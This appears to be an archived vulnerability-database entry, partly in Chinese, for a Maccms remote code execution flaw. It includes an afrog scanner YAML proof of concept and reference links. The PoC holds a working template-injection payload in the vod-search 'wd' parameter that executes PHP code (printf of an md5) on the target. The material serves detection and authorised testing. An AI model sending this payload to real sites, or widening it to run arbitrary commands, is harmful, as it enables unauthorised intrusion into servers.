---
title: 'maccms-rce: Maccms RCE'
cve: ''
severity: 高危
type: ''
vendor: maccms
product: Maccms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/maccms-rce.yaml
biupoc_url: https://poc.biu.life/ti/lIIBOcT7jDFy7tSf47XJukuGf2uMuIjGydVedDmhR1_Ojl0Yeq_qBdQt
references:
- https://mochazz.github.io/2020/01/08/maccmsV8%E5%89%8D%E5%8F%B0RCE(preg_match%E7%BB%95%E8%BF%87)/
- https://zhuanlan.zhihu.com/p/100229909
- https://www.cnpanda.net/codeaudit/660.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Maccms/Maccms%208.x%28%E8%8B%B9%E6%9E%9Ccms%29%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://app.opencve.io/cve/?vendor=maccms
- https://s4e.io/tools/maccms-remote-code-execution-cnvd-2018-01089
- https://developer.aliyun.com/article/840253
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Maccms/Maccms%E5%90%8E%E9%97%A8/
---

# maccms-rce: Maccms RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lIIBOcT7jDFy7tSf47XJukuGf2uMuIjGydVedDmhR1_Ojl0Yeq_qBdQt) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Maccms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Maccms RCE

## PoC

```yaml
id: maccms-rce

info:
  name: Maccms RCE
  author: hanxiansheng26
  severity: critical
  description: |-
    Maccms RCE
  tags: maccms,rce
  created: 2025/03/27

set:
  r: randomInt(800000000, 1000000000)
rules:
  r0:
    request:
      method: GET
      path: /index.php?m=vod-search&wd={if-A:printf(md5({{r}}))}{endif-A}
    expression: response.body.bcontains(bytes(md5(string(r))))
expression: r0()
```

独立文件：[`pocs/2025/2025_maccms-rce-maccms-rce.yaml`](../../pocs/2025/2025_maccms-rce-maccms-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/maccms-rce.yaml
- https://mochazz.github.io/2020/01/08/maccmsV8%E5%89%8D%E5%8F%B0RCE(preg_match%E7%BB%95%E8%BF%87)/
- https://zhuanlan.zhihu.com/p/100229909
- https://www.cnpanda.net/codeaudit/660.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Maccms/Maccms%208.x%28%E8%8B%B9%E6%9E%9Ccms%29%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://app.opencve.io/cve/?vendor=maccms
- https://s4e.io/tools/maccms-remote-code-execution-cnvd-2018-01089
- https://developer.aliyun.com/article/840253
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Maccms/Maccms%E5%90%8E%E9%97%A8/
